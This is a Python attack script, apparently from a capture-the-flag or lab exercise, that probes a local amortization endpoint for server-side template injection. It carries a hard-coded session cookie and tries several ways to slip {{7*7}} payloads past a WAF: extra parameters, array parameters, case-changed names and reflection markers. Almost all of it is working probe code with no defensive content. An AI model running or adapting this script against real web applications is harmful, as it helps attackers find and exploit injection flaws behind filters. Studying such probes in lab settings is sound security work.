import requests

TARGET = "http://127.0.0.1:32789/amortization"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}

def get_status_and_len(param_name, param_value):
    try:
        r = requests.get(TARGET, params={param_name: param_value}, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code, len(r.text), r.text[:300]
    except Exception as e:
        return None, None, str(e)

# Key insight from previous test:
# - term={{7*7}} -> 400 (WAF blocks)
# - t={{7*7}} -> 500 (no WAF, but causes error because 't' is not expected)
# - term=60 -> 200 (normal)
# 
# Hypothesis: The app reads 'term' parameter and renders it in template.
# When we send 't' instead of 'term', the app gets None for 'term' and crashes.
# But what if we send BOTH? term=60 (to satisfy the app) AND t={{7*7}} (extra param)?
# Or what if the WAF only checks 'term' but the template renders ALL params?

print("[*] Test 1: Send term=60 with extra SSTI param")
tests = [
    ("term_only_safe", {"term": "60"}),
    ("term_plus_t_ssti", {"term": "60", "t": "{{7*7}}"}),
    ("term_plus_extra_ssti", {"term": "60", "extra": "{{7*7}}"}),
    ("term_ssti_in_value", {"term": "60{{7*7}}"}),  # Maybe WAF only checks exact match?
    ("term_with_prefix", {"term": "x{{7*7}}"}),
    ("term_numeric_ssti", {"term": "7*7"}),  # No braces - already tested, returns 200
]

for name, params in tests:
    try:
        r = requests.get(TARGET, params=params, cookies=COOKIE, allow_redirects=False, timeout=10)
        has_49 = "49" in r.text and "{{" not in r.text
        snippet = ""
        if has_49:
            snippet = "[!!!] SSTI RENDER DETECTED!"
        elif r.status_code == 200:
            # Check if response differs from baseline
            snippet = f"Normal ({len(r.text)}B)"
        else:
            snippet = r.text[:100].replace('\n', ' ')
        print(f"  {name:<25} -> {r.status_code} len={len(r.text):<8} has49={has_49} | {snippet}")
    except Exception as e:
        print(f"  {name:<25} -> ERROR: {e}")

# Test 2: Check if the 500 from alt params contains any useful info
print("\n[*] Test 2: Analyze 500 response from alt params for SSTI clues")
alt_params = ["t", "te", "ter", "terms", "period"]
for p in alt_params:
    status, length, body = get_status_and_len(p, "{{7*7}}")
    # Check if body contains any reflection or debug info
    has_reflection = "{{7*7}}" in body or "7*7" in body
    has_debug = "traceback" in body.lower() or "error" in body.lower() or "jinja" in body.lower()
    print(f"  {p}={{7*7}} -> {status} len={length} reflect={has_reflection} debug={has_debug}")
    if has_debug or has_reflection:
        print(f"    Body: {body[:200]}")

# Test 3: Try sending term as array/list to bypass WAF
print("\n[*] Test 3: Array parameter bypass")
try:
    # Send term as list: term[]=60&term[]={{7*7}}
    r = requests.get(TARGET, params=[("term[]", "60"), ("term[]", "{{7*7}}")], 
                    cookies=COOKIE, allow_redirects=False, timeout=10)
    print(f"  term[] array -> {r.status_code} len={len(r.text)}")
    if "49" in r.text and "{{" not in r.text:
        print(f"  [!!!] SSTI RENDER! Snippet: {r.text[:300]}")
except Exception as e:
    print(f"  term[] array -> ERROR: {e}")

# Test 4: Try parameter pollution with different casing
print("\n[*] Test 4: Case variation bypass")
case_tests = ["Term", "TERM", "tErM", "tERM"]
for ct in case_tests:
    try:
        r = requests.get(TARGET, params={ct: "{{7*7}}"}, cookies=COOKIE, allow_redirects=False, timeout=5)
        has_49 = "49" in r.text and "{{" not in r.text
        print(f"  {ct}={{7*7}} -> {r.status_code} len={len(r.text)} has49={has_49}")
        if has_49:
            print(f"    [!!!] RENDER! Snippet: {r.text[:200]}")
    except Exception as e:
        print(f"  {ct} -> ERROR: {e}")

# Test 5: Check if /amortization reflects ANY user input at all
print("\n[*] Test 5: Reflection check with unique markers")
markers = ["MARKER_AAA", "MARKER_BBB"]
for m in markers:
    try:
        r = requests.get(TARGET, params={"term": "60", "x": m}, cookies=COOKIE, timeout=5)
        reflected = m in r.text
        print(f"  Extra param x={m} -> reflected={reflected}")
    except:
        pass

# Also check if term value itself is reflected
try:
    r = requests.get(TARGET, params={"term": "UNIQUE_TERM_VAL"}, cookies=COOKIE, timeout=5)
    print(f"  term=UNIQUE_TERM_VAL -> reflected={'UNIQUE_TERM_VAL' in r.text} status={r.status_code}")
except:
    pass

print("\n[*] Done.")
